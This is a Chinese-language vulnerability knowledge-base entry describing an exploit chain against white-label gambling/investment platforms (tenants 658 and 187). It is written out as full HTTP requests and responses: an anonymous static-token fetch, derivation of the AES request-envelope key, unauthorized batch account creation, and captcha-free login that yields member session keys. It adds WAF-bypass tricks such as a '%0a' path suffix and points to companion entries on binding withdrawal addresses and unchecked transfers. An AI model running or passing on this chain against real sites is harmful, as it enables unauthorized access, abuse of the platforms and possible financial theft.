# 白标资金盘：匿名批量建号 → 免验证码 agent/login 直取会员会话（siteCode 658 / 187）

## 0. 与 kb 786 的区别（别重复劳动，也别把结论抄错）

同端点 `/hall/api/agent/promote/batchCreateAccount` 已在 kb 786（租户 132 / CNY）记过一条，
但与本条**结论不同**，复用前先分清：

| | kb 786（siteCode 132） | 本条（siteCode 658 / 187） |
|---|---|---|
| 入参 accountType | 2（Normal） | **5（Agent）/ 9（Promote）**，服务端接受但强制落库为 2 |
| 账号真实落库 | 是 | 是（回显 succeedList） |
| 后续会话 | **不可得**：`member/login%0a` 过 geetest4 后仍被 1131 Network abnormality 拦在签发前 | **可得**：这两户的 `member/agent/login` **无验证码**，直接回 session_key |
| 结论 | 仅建号原语 | **建号 + 会话闭环**（仍不是代理后台越权） |

> 关键：`agent/login` 是否要验证码是**按租户而异的**。同平台 2186 租户用自铸号打同一接口
> 回 `code=1125` + 极验（icon 型），说明不存在统一拦截层，必须逐租户实测。

## 1. 前置条件

1. `/hall/api` 前缀可达（源站 IP 直连或同 IP 落地域）。本机有系统代理时：
   `curl --noproxy '*'` / `requests.trust_env=False`，否则代理页会造出假 200（本类目标第一大误判源）。
2. 站点头 `siteCode: <租户号>` + `currency: <该户启用币种，资金盘多为 USDT，本例 658=BRL、187=INR>`。
   币种写错回 410099 / currency closed，别误判成已修复。
3. **公开 staticToken**：匿名 `GET /hall/api/gohal/getSysInfo?os_type=4` 的 `data.token`，
   平台级共享、前端 bundle 内联，**不是用户凭据**。
4. 无需注册 / 登录 / Cookie / 设备态 / 签名 / 人机验证。
5. python3 + requests + pycryptodome。

## 2. 复现步骤

### 2.1 匿名取 staticToken

```http
GET /hall/api/gohal/getSysInfo?os_type=4 HTTP/1.1
Host: <TARGET>
siteCode: 658
currency: BRL
```

取 `data.token`。

### 2.2 派生信封键

```
k1 = md5(staticToken + md5hex(staticToken))[2:18]     # 16 字节
IV = b"5421698523412578"
body = base64( AES-128-CBC(k1, IV, zeroPad(json)) )
```

同族平台该值为 `46233ef7d5e864a0`（由公开 token 派生，非用户凭据）。
无会话的资源一律用 **k1**；用 `kuid=md5(token+username)[:16]` 会回 `41060 Packet analysis error`
——那是**信封键选错**，不是权限拒绝。

### 2.3 匿名批量建号（accountType=5 / 9）

```http
POST /hall/api/agent/promote/batchCreateAccount HTTP/1.1
Host: <TARGET>
siteCode: 658
currency: BRL
token: <STATIC_TOKEN>
x-version: 9
x-data-mode: chipher
Content-Type: text/plain

<base64(AES-128-CBC(k1, IV, zeroPad({"accountType":5,"list":[{"username":"<新账号>","password":"<口令>"}],"time":<epoch秒>})))>
```

响应（200 / 216B，明文 JSON）：

```json
{"code":1,"msg":"返回成功","data":{"succeedList":[{"username":"<新账号>","password":"<口令>"}],"failedList":null}}
```

`accountType` 传 5 或 9 都被接受；187 户（siteCode 187 / currency INR）同形态、同回显。

### 2.4 免验证码登录，直取会员会话

```http
POST /hall/api/member/agent/login HTTP/1.1
Host: <TARGET>
data-is-agent-pc: 1
siteCode: 658
currency: BRL
token: <STATIC_TOKEN>
x-version: 9
x-data-mode: chipher
Content-Type: text/plain

<base64(AES-128-CBC(k1, IV, zeroPad({
  "domain":"https://<代理台域名>","clientType":5,"jpush_id":"",
  "loginId":"<uuid>","deviceHash":"<md5>",
  "os_type":4,"deviceOsType":4,"deviceModel":"Windows Chrome",
  "platformType":"1001","operationId":0,"pkgId":1,"fromClub":3,
  "networkType":"4g","version":8,
  "username":"<新账号>","userpass":"<口令>"})))>
```

成功回显（658：200 / 3328B；187：200 / 3180B）：

```json
{"code":1,"data":{"session_key":"<39位>","username":<uid>,"account_type":2,"parentId":0,"promoter_status":0}}
```

`session_key` 即完整会员会话凭证（后续 `token:` 头直接填它）。
注意 `account_type=2` —— **请求要的是 Agent，落的是 Normal**。

### 2.5 用会话验证身份与限界

会话信封改成 `kuid = md5(session_key + uid)[:16]`，带 `x-object-id: {"uid":"<uid>"}`：

```http
POST /hall/api/agent/promote/report/indexInfo HTTP/1.1
Host: <TARGET>
siteCode: 658
token: <SESSION_KEY>
x-object-id: {"uid":"<uid>"}
x-version: 9
x-data-mode: chipher
Content-Type: text/plain

<base64(AES-128-CBC(kuid, IV, zeroPad({})))>
```

实测回 `200 / 1836B`：

```json
{"code":1,"data":{"agentLevel":0,"parentUserIdx":0,"parentUsername":"","directMembers":0,"totalCommission":0,"canTakeCommission":0}}
```

`/agent/promote/directMembers` → `{"more":false,"totalRecords":0,"list":[]}`；
`/agent/promote/agentBasic` → `{"isProAgent":false}`。

## 3. 判据

| 现象 | 结论 |
|---|---|
| batchCreateAccount 200 + `code=1` + `succeedList[{username,password}]` | 未授权建号成立，账号已落库 |
| agent/login 200 + `code=1` + 有 `session_key` + `account_type=2` | 免验证码取得真实会员会话 |
| agent/login 回 `code=1125` + `{"icon":...}` 极验参数 | 该租户有 icon 型极验，链断在此（2186 即此） |
| 回 `code=1124` + 一串 md5 | 打到会员 `login%0a` 侧的人机验证前置层，说明账号真实存在、口令正确 |
| `code=0, errorCode=41060, "Packet analysis error"` | 信封键选错（用了 kuid），**不是无权限**；换回 k1 |
| `HTTP 403` + 13B "403 forbidden" | 边缘 WAF 对「POST + 敏感精确路径」的规则；加 `x-version: 9` 或路径尾部 `%0a` |
| 返回 HTML / SPA 外壳 | 命中代理页或 nginx 兜底：`--noproxy '*'` / `trust_env=False`，核对 Host/SNI |
| `410099` / currency closed | `currency` 头与该租户不符 |
| agent 读路由有 code=1 但数据全 0/空 | 不是接口坏了，是自身作用域为空（见 §5） |

## 4. 常见失败原因

1. **把 accountType=5/9 当成拿到了 Agent 权限**：服务端只接受参数、落库强制 `account_type=2`，
   读面全空。判断角色要看 login 回显的 `account_type`，不是请求里写的值。
2. **以为"某户 agent/login 要验证码"= 全平台都要**：按租户而异，必须逐户实测。
3. 信封键选错（41060 被当成权限拒绝）。
4. 把 staticToken 当用户会话：它是平台级公开值，直接填 `token` 头即可。
5. 漏 `x-version: 9` → 边缘 403；漏 `data-is-agent-pc: 1` → 可能落到会员侧逻辑而不是代理侧。
6. 走系统代理 → 假 200。

## 5. 影响边界（重要，别夸大）

- **成立**：匿名批量建号（真实落库）；绕过注册与人机验证；批量获取**可用会员会话**（account_type=2）。
- **不成立**：代理后台权限。`accountType=5/9` 被服务端强制降级为 Normal(2)，
  `agentLevel=0`、`isProAgent=false`、`directMembers=[]`、`totalCommission=0`，
  即**读不到任何他人客户/提现地址/加款权限**，也做不了改址、加款、代收。
  想把这条链推到资金动作，得另找「角色提升」缺陷（本缺陷不含），或走同族已确认的出金绑定/转账确认类条目。
- **复现纪律**：只建 1 个账号证明即可，不要往生产库批量塞数据；本链路已产生真实账号，用完按流程处置。

## 6. 关联

- kb 786：同端点、租户 132，accountType=2，会话不可得（1131）——与本条构成对照。
- kb 788（`member/temporaryAccountLogin` 匿名铸 Temporary 会话）、kb 647 / 758（`member/register%0a` 注册链）
  ——账号面同类替代路径，互相对照哪个租户开哪条。
- kb 725 / 573：`agent/promote/**` 只读面（佣金榜、代理配置）。
- kb 679（bindCrypto 无二次验证绑出金地址）、kb 700（transferConfirm 转账存款无校验）——拿到会员会话后的资金侧落点。